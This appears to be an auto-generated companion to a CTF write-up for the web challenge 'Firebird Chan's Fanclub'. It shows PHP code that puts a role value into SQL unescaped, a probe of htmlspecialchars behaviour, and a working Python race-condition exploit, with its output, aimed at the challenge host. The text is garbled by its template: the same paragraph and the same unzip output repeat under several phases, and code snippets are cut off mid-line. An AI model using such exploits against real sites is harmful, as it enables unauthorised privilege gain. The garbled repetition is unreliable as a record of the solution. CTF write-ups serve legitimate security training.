# Firebird Chan's Fanclub (First Blooded)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-980E6B5046A7D13B`
> Repository: siunam321/CTF-Writeups
> Original path: HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Fanclub/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Fanclub/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** HKUST Firebird CTF Competition 2025
**Difficulty:** 

## Description

Solved by: @siunam 1 solves / 1000 points Author: @vow Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Solved by: @siunam 1 solves / 1000 points Author: @vow Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Firebird Chan's Fanclub (First Blooded) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: When we go to the index page, it redirects us to /login.php, which means we need to be authenticated first. Let's register a new account and login! After logging in, we can go to the "Play" page to play the quiz: If we answered all 5 questions, we'll be redirected to /leaderboard.php, which shows all users' score: We can also go to the "Flag" page. However, it's limited to role "Member": Hmm... Let's figure out how to become a member! In this challenge, we can download a file: After

```php
$role = $_POST['role'];
$stmt = $conn->prepare("SELECT * FROM users WHERE Username = ? AND Role = '$role';");
$stmt->bind_param("s", $_POST['username']);
$stmt->execute();
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:58(HKT)]
└> file source.zip 
source.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:59(HKT)]
└> unzip source.zip 
Archive:  source.zip
   creating: database/
  inflating: database/db.sql         
  inflating: database/Dockerfile     
  inflating: database/my.cnf         
  [...]
  inflating: website/env/register.php  
  inflating: website/env/style.css   
  inflating: website/php.ini
...

[...]

...
if (isset($_POST['username']) && isset($_POST['password']) && !empty($_POST['username']) && !empty($_POST['password'])) {
    $conn = OpenCon();
    $stmt = $conn->prepare("SELECT * FROM users WHERE Username = ?;");
    $stmt->bind_param("s", $_POST['username']);
    $stmt->execute();
    $res = $stmt->get_result();
    $row = $res->fetch_array

### enumeration: Enumeration (command 2)

Index page: When we go to the index page, it redirects us to /login.php, which means we need to be authenticated first. Let's register a new account and login! After logging in, we can go to the "Play" page to play the quiz: If we answered all 5 questions, we'll be redirected to /leaderboard.php, which shows all users' score: We can also go to the "Flag" page. However, it's limited to role "Member": Hmm... Let's figure out how to become a member! In this challenge, we can download a file: After

Documented artifact:
CREATE TABLE `users` (
    `UserId` INT NOT NULL AUTO_INCREMENT,
    `Username` VARCHAR(255) NOT NULL,
    `Password` TEXT NOT NULL,
    `Role` ENUM('Guest', 'Member') NOT NULL DEFAULT 'Member',
    PRIMARY KEY (UserId),
    UNIQUE (Username)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;

CREATE TABLE `scores` (
    `Username` varchar(255) NOT NULL,
    `Score` INT NOT NULL,
    `Role` ENUM('Guest', 'Member') NOT NULL DEFAULT 'Member',
    PRIMARY KEY (Username),
    UNIQUE (Username)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:58(HKT)]
└> file source.zip 
source.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:59(HKT)]
└> unzip source.zip 
Archive:  source.zip
   creating: database/
  inflating: database/db.sql         
  inflating: database/Dockerfile     
  inflating: database/my.cnf         
  [...]
  inflating: website/env/register.php  
  inflating: website/env/style.css   
  inflating: website/php.ini
...

[...]

...
if (isset($_POST['username']) && isset($_POST['password']) && !empty($_POST['username']) && !empty($_POST['password'])) {
    $conn = OpenCon();
    $stmt = $conn->prepare("SELECT * FROM users WHERE Username = ?;");
    $stmt->bind_param("s", $_POST['username']);
    $stmt->execute();
    $res = $stmt->get_result();
    $row = $res->fetch_array

### enumeration: Enumeration (command 3)

Index page: When we go to the index page, it redirects us to /login.php, which means we need to be authenticated first. Let's register a new account and login! After logging in, we can go to the "Play" page to play the quiz: If we answered all 5 questions, we'll be redirected to /leaderboard.php, which shows all users' score: We can also go to the "Flag" page. However, it's limited to role "Member": Hmm... Let's figure out how to become a member! In this challenge, we can download a file: After

```php
<?php
$username = "Firebird Chan";

for ($i=0; $i < 0xff + 1; $i++) { 
    $input = $username . chr($i);
    $afterEncoding = htmlspecialchars($input);

    if (strlen($afterEncoding) === strlen($username)) {
        echo "[+] Found a discrepancy! After HTML escaping: $afterEncoding | Hex character: " . dechex($i) . "\n";
    }
}

// check for unicode characters
for ($i=0x1000; $i < 0xffff + 1; $i++) { 
    $input = "Firebird Chan" . mb_chr($i, 'UTF-8');
    $afterEncoding = htmlspecialchars($input);

    if (strlen($afterEncoding) === strlen($username)) {
        echo "[+] Found a discrepancy! After HTML escaping: $afterEncoding | Character: " . dechex($i) . "\n";
    }
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:58(HKT)]
└> file source.zip 
source.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|18:59:59(HKT)]
└> unzip source.zip 
Archive:  source.zip
   creating: database/
  inflating: database/db.sql         
  inflating: database/Dockerfile     
  inflating: database/my.cnf         
  [...]
  inflating: website/env/register.php  
  inflating: website/env/style.css   
  inflating: website/php.ini
...

[...]

...
if (isset($_POST['username']) && isset($_POST['password']) && !empty($_POST['username']) && !empty($_POST['password'])) {
    $conn = OpenCon();
    $stmt = $conn->prepare("SELECT * FROM users WHERE Username = ?;");
    $stmt->bind_param("s", $_POST['username']);
    $stmt->execute();
    $res = $stmt->get_result();
    $row = $res->fetch_array

### exploitation: Exploitation

Armed with the above information, we can get the flag via the following steps: 1. Keep spamming the login and get flag request (The login username and password is the one in the next step) 2. During the above step, register a new account To automate the above steps, I wrote the following solve Python script: solve.py Note: It might require to take a lot of tries. Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import asyncio
import aiohttp
import random
import re
from string import ascii_letters, digits

class Solver():
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.RANDOM_USERNAME_AND_PASSWORD = ''.join(random.choice(ascii_letters + digits) for _ in range(10))
        self.REGISTER_ENDPOINT = f'{self.baseUrl}/register.php'
        self.LOGIN_ENDPOINT = f'{self.baseUrl}/login.php'
        self.GET_FLAG_ENDPOINT = f'{self.baseUrl}/flag.php'
        self.LOGIN_REGISTER_BODY_DATA = {
            'username': self.RANDOM_USERNAME_AND_PASSWORD,
            'password': self.RANDOM_USERNAME_AND_PASSWORD
        }
        self.FLAG_REGEX_PATTERN = re.compile('(firebird{.*?})')

    async def sendLoginAndGetFlagRequest(self):
        async with aiohttp.ClientSession() as session:
            # print('[*] Sending login and get flag requests...')
            await session.post(self.LOGIN_ENDPOINT, data=self.LOGIN_REGISTER_BODY_DATA)
            async with session.get(self.GET_FLAG_ENDPOINT) as response:
                if response.status != 200:
                    return None
                
                responseText = await response.text()
                if 'firebird{' not in responseText:
                    return None

                return responseText

    async def register(self):
        print('[*] Waiting for spamming login requests...')
        await asyncio.sleep(1)

        print(f'[*] Registering user {self.RANDOM_USERNAME_AND_PASSWORD}...')
        async with aiohttp.ClientSession() as session:
            await session.post(self.REGISTER_ENDPOINT, data=self.LOGIN_REGISTER_BODY_DATA)
        print('[*] User registered. If there\'s no flag, exit the program, as we didn\'t win the race window')

    async def raceConditionWorker(self, workerNumber):
        print(f'[*] Race condition worker #{workerNumber}: Win the race window in role updating...')

        while True:
            result = await self.sendLoginAndGetFlagRequest()
            if result is not None:
                return result

    async def solve(self, numberOfWorkers=2):
        tasks = list()

        for workerNumber in range(numberOfWorkers):
            tasks.append(self.raceConditionWorker(workerNumber))
        tasks.append(self.register())

        results = await asyncio.gather(*tasks)
        for result in results:
            if result is None:
                continue

            print(result)
            match = self.FLAG_REGEX_PATTERN.search(result)
            if match is None:
                continue

            flag = match.group(1)
            print(f'[+] Flag: {flag}')
            exit(0)

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'http://phoenix-chal.firebird.sh:36006'
    solver = Solver(baseUrl)

    numberOfWorkers = 5
    asyncio.run(solver.solve(numberOfWorkers))
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Fanclub)-[2025.01.13|21:18:08(HKT)]
└> python3 solve.py
[*] Race condition worker #0: Win the race window in role updating...
[*] Race condition worker #1: Win the race window in role updating...
[*] Race condition worker #2: Win the race window in role updating...
[*] Race condition worker #3: Win the race window in role updating...
[*] Race condition worker #4: Win the race window in role updating...
[*] Waiting for spamming login requests...
[*] Registering user KWSfbzOLZ0...
[*] User registered. If there's no flag, exit the program, as we didn't win the race window
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Fanclub/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Fanclub/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
